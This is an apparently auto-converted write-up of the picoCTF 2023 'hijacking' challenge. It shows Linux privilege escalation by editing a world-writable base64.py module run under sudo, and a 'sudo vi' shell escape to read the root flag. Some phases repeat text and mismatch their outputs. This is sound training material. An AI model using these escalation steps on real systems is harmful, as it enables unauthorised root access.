# hijacking

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B47649879F91E48`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2023/Binary_Exploitation/hijacking.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Binary_Exploitation/hijacking.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/352

## Concept

Challenge link: https://learn.cylabacademy.org/library/352

## Objective

Reproduce the documented solution for hijacking and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Connect to the server
- Connect to the server (command 2)
- Check for sudo privileges

## Tools

python, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/352

**Expected:** Level: Medium
Points: 200
Tags: picoCTF 2023, Binary Exploitation, privilege_escalation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: THEONESTE BYAGUTANGAZA

Description:
Getting root access can allow you to read the flag. 
Luckily there is a python file that you might like to play with.

Through Social engineering, we've got the credentials to use on the server. 
SSH is running on the server.
saturn.picoctf.net 52735
Username: picoctf
Password: <REDACTED_SECRET>
 
Hints:
1. Check for Hidden files
2. No place like Home:)

### analysis: Connect to the server

We start by connecting to the server And then we look for the python file mentioned in the challenge description The python script is owned by root and we are not allowed to modify it. Let's check what it contains

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2023/Binary_Exploitation/hijacking]
└─$ ssh -p 52735 picoctf@saturn.picoctf.net
The authenticity of host '[saturn.picoctf.net]:52735 ([{target_ip}]:52735)' can't be established.
ED25519 key fingerprint is SHA256:lAxuAwDPxkngr5Aw0vqCbwmNz/+0ii8HjltkWeRcMjw.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[saturn.picoctf.net]:52735' (ED25519) to the list of known hosts.
picoctf@saturn.picoctf.net's password:
<REDACTED_SECRET> to Ubuntu 20.04.5 LTS (GNU/Linux 5.19.0-1024-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

picoctf@challenge:~$
```

**Expected:** picoctf@challenge:~$ ls -la
total 16
drwxr-xr-x 1 picoctf picoctf   20 Nov  4 15:38 .
drwxr-xr-x 1 root    root      21 Aug  4 21:10 ..
-rw-r--r-- 1 picoctf picoctf  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 picoctf picoctf 3771 Feb 25  2020 .bashrc
drwx------ 2 picoctf picoctf   34 Nov  4 15:38 .cache
-rw-r--r-- 1 picoctf picoctf  807 Feb 25  2020 .profile
-rw-r--r-- 1 root    root     375 Mar 16  2023 .server.py

### analysis: Connect to the server (command 2)

We start by connecting to the server And then we look for the python file mentioned in the challenge description The python script is owned by root and we are not allowed to modify it. Let's check what it contains

```python
picoctf@challenge:~$ cat .server.py 
import base64
import os
import socket
ip = 'picoctf.org'
response = os.system("ping -c 1 " + ip)
#saving ping details to a variable
host_info = socket.gethostbyaddr(ip) 
#getting IP from a domaine
host_info_to_str = str(host_info[2])
host_info = base64.b64encode(host_info_to_str.encode('ascii'))
print("Hello, this is a part of information gathering",'Host: ', host_info)
```

**Expected:** picoctf@challenge:~$ ls -la
total 16
drwxr-xr-x 1 picoctf picoctf   20 Nov  4 15:38 .
drwxr-xr-x 1 root    root      21 Aug  4 21:10 ..
-rw-r--r-- 1 picoctf picoctf  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 picoctf picoctf 3771 Feb 25  2020 .bashrc
drwx------ 2 picoctf picoctf   34 Nov  4 15:38 .cache
-rw-r--r-- 1 picoctf picoctf  807 Feb 25  2020 .profile
-rw-r--r-- 1 root    root     375 Mar 16  2023 .server.py

### privilege_escalation: Check for sudo privileges

Next, let's check what we can run with sudo As expected we can run the server file with python but we can also run vi.

```bash
picoctf@challenge:~$ sudo -l
Matching Defaults entries for picoctf on challenge:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User picoctf may run the following commands on challenge:
    (ALL) /usr/bin/vi
    (root) NOPASSWD: /usr/bin/python3 /home/picoctf/.server.py
```

### analysis: Hijack a python module - part 1

We will try to hijack one of the python modules used in the server file, that is base64, os or socket. First we find the path that python uses Next, we check the file permissions for the module files in the /usr/lib/python3.8 directory Ah perfect, we can modify the base64.py file. But we still don't know the name of the flag file.

```bash
picoctf@challenge:/usr/lib/python3.8$ ls -la base64.py os.py socket.py
-rwxrwxrwx 1 root root 20382 May 26 14:05 base64.py
-rw-r--r-- 1 root root 38995 May 26 14:05 os.py
-rw-r--r-- 1 root root 35243 May 26 14:05 socket.py
```

**Expected:** picoctf@challenge:~$ python3
Python 3.8.10 (default, May 26 2023, 14:05:08) 
[GCC 9.4.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> import sys
>>> print(sys.path)
['', '/usr/lib/python38.zip', '/usr/lib/python3.8', '/usr/lib/python3.8/lib-dynload', '/usr/local/lib/python3.8/dist-packages', '/usr/lib/python3/dist-packages']
>>> exit()

### flag_recovery: Find out the flag file name

We can use vi to read the /root directory just like any file The result is So now we know that the flag file is /root/.flag.txt.

**Expected:** picoctf@challenge:/usr/lib/python3.8$ sudo vi /root/
[sudo] password for picoctf:
...
" ============================================================================
" Netrw Directory Listing                                        (netrw v165)
"   /root
"   Sorted by      name
"   Sort sequence: [\/]$,\,\.h$,\.c$,\.cpp$,\~\=\*$,*,\.o$,\.obj$,\.info$,\.swp$,\.bak$,\~$
"   Quick Help: :help  -:go up dir  D:delete  R:rename  s:sort-by  x:special
" ==============================================================================
../                                                                                                                                                                             
./
.vim/
.bashrc
.flag.txt
.profile

### analysis: Hijack a python module - part 2

We add the following line to the base64.py file after the shebang)

```python
print(open('/root/.flag.txt', 'r').read())
```

### flag_recovery: Get the flag

And finally we run the server with sudo to get the flag

```bash
picoctf@challenge:/usr/lib/python3.8$ sudo python3 ~/.server.py
<REDACTED_FLAG>

sh: 1: ping: not found
Traceback (most recent call last):
  File "/home/picoctf/.server.py", line 7, in 
    host_info = socket.gethostbyaddr(ip)
socket.gaierror: [Errno -5] No address associated with hostname
```

### exploitation: Alternative solution

A more direct approach would be to use vi to launch a shell directly For additional information, please see the references below.

**Expected:** picoctf@challenge:~$ sudo vi -c ':!/bin/sh'
[sudo] password for picoctf: 

# cd /root
# ls -la
total 12
drwx------ 1 root root   23 Aug  4 21:12 .
drwxr-xr-x 1 root root   51 Nov  4 16:06 ..
-rw-r--r-- 1 root root 3106 Dec  5  2019 .bashrc
-rw-r--r-- 1 root root   43 Aug  4 21:12 .flag.txt
-rw-r--r-- 1 root root  161 Dec  5  2019 .profile
# cat .flag.txt 
<REDACTED_FLAG>

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2023/Binary_Exploitation/hijacking.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/Binary_Exploitation/hijacking.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
